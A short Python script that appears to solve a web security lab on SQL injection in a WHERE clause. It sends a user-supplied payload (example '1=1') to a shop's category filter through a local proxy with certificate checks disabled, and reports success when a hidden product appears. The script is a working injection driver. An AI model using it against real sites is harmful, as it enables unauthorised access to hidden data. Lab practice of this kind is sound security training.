# Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}

def sqli(url: str, payload: str):
    uri = "/filter?category="
    try:
        r = requests.get(url + uri + payload, proxies=proxies, verify=False)
    except requests.exceptions.ProxyError:
        print(f"Connection refused! Check your proxy: {proxies}")
        return False

    # check if the shop displays unreleased items
    return "Vintage Neck Defender" in r.text

def main():
    try:
        url = sys.argv[1].strip()
        payload = sys.argv[2].strip()
    except IndexError:
        print("[-] Usage: <url> <payload>")
        print('[-] Example: www.example.com "1=1"')
        return

    result = sqli(url, payload)
    if result:
        print("[+] SQLi successful!")
    else:
        print("[-] SQLi failed!")

if __name__ == "__main__":
    main()